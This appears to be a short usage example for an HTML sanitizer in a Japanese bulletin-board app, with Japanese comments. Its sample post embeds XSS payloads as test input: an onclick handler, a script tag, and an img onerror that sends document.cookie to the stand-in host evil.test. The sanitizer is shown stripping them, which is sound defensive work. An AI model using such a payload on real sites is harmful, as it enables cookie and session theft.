import { DEFAULT_ALLOWED, sanitizeHtml, stripTags } from './htmlSanitize';

// 掲示板の投稿（リッチテキストエディターの出力）を保存前・表示前に通す
const posted = `<p>来週の<b>勉強会</b>は<a href="https://example.com/event" onclick="steal()">こちら</a></p>
<img src=x onerror="fetch('https://evil.test/?c='+document.cookie)">
<script>alert('xss')</script>`;

console.log(sanitizeHtml(posted));
// <p>来週の<b>勉強会</b>は<a href="https://example.com/event" rel="noopener noreferrer nofollow">こちら</a></p>
// <img src="x">

// class を使うエディター（コードの色分けなど）だけ許す
const html = sanitizeHtml(posted, { allowed: { ...DEFAULT_ALLOWED, code: ['class'], span: ['class'] }, maxLength: 20_000 });

// 通知メール・一覧の抜粋は文字だけで
console.log(stripTags(posted).slice(0, 40));
void html;
